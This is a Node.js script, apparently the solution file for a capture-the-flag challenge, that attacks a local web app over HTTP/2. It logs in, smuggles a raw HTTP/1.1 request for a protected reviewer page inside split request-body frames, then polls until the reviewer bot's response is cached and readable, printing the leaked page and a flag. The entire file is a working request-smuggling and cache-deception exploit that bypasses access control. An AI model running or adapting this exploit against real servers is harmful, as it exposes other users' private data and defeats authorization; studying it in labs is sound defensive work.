const http2 = require('http2');

const BASE = process.argv[2] || 'https://127.0.0.1:18443';
const USERNAME = process.argv[3] || 'mahasiswa01';
const PASSWORD = process.argv[4] || 'tugaskita123';
const TARGET_ID = 481;

const client = http2.connect(BASE, { rejectUnauthorized: false });
client.on('error', (e) => { console.error('connection error:', e.message); process.exit(1); });

function req(method, path, { headers = {}, body = null, chunks = null } = {}) {
  return new Promise((resolve, reject) => {
    const stream = client.request({ ':method': method, ':path': path, ...headers });
    const out = [];
    let respHeaders = {};
    stream.on('response', (h) => { respHeaders = h; });
    stream.on('data', (c) => out.push(c));
    stream.on('end', () =>
      resolve({ status: respHeaders[':status'], headers: respHeaders, body: Buffer.concat(out).toString('utf8') })
    );
    stream.on('error', reject);
    if (chunks) {
      (async () => {
        for (const c of chunks) {
          stream.write(c);
          await new Promise((r) => setImmediate(r));
        }
        stream.end();
      })();
    } else if (body !== null) {
      stream.end(body);
    } else {
      stream.end();
    }
  });
}

async function main() {
  console.log('[*] logging in...');
  const login = await req('POST', '/login', {
    headers: { 'content-type': 'application/x-www-form-urlencoded' },
    body: `username=${encodeURIComponent(USERNAME)}&password=${encodeURIComponent(PASSWORD)}`,
  });
  const setCookie = login.headers['set-cookie'];
  if (!setCookie) throw new Error(`login failed (status ${login.status})`);
  const cookie = (Array.isArray(setCookie) ? setCookie[0] : setCookie).split(';')[0];
  console.log('    ok, cookie acquired');

  console.log('[*] confirming /reviewer/* is blocked normally...');
  const before = await req('GET', `/reviewer/submission/${TARGET_ID}`, { headers: { cookie } });
  console.log(`    status ${before.status} (expected 401/403)`);

  console.log('[*] sending H2 request whose body spans two DATA frames...');
  console.log('    (frame 1: legit submission text, frame 2: a smuggled raw HTTP/1.1 request)');
  const legit = 'draft tugas.';
  const smuggled = `GET /reviewer/submission/${TARGET_ID} HTTP/1.1\r\nHost: 127.0.0.1\r\nConnection: keep-alive\r\n\r\n`;
  const smuggle = await req('POST', '/api/submissions', {
    headers: { cookie, 'content-type': 'text/plain' },
    chunks: [Buffer.from(legit, 'latin1'), Buffer.from(smuggled, 'latin1')],
  });
  console.log(`    status ${smuggle.status} - ${smuggle.body}`);

  console.log('[*] polling until the reviewer bot\'s response gets misrouted into the cache...');
  const deadline = Date.now() + 30000;
  while (Date.now() < deadline) {
    await new Promise((r) => setTimeout(r, 500));
    await req('GET', '/assignments', { headers: { cookie } }); // flush the shared pipe
    const check = await req('GET', `/reviewer/submission/${TARGET_ID}`, { headers: { cookie } });
    if (check.status === 200 && check.headers['x-cache'] === 'HIT') {
      console.log('\n[+] x-cache: HIT - cache deception succeeded\n');
      console.log(check.body);
      const flagMatch = /HackToday26\{[^}]+\}/.exec(check.body);
      if (flagMatch) console.log(`\nFLAG: ${flagMatch[0]}`);
      client.close();
      return;
    }
  }
  console.error('[-] timed out waiting for the reviewer bot to poll - try again');
  client.close();
  process.exitCode = 1;
}

main().catch((e) => { console.error('solve.js error:', e); process.exit(1); });
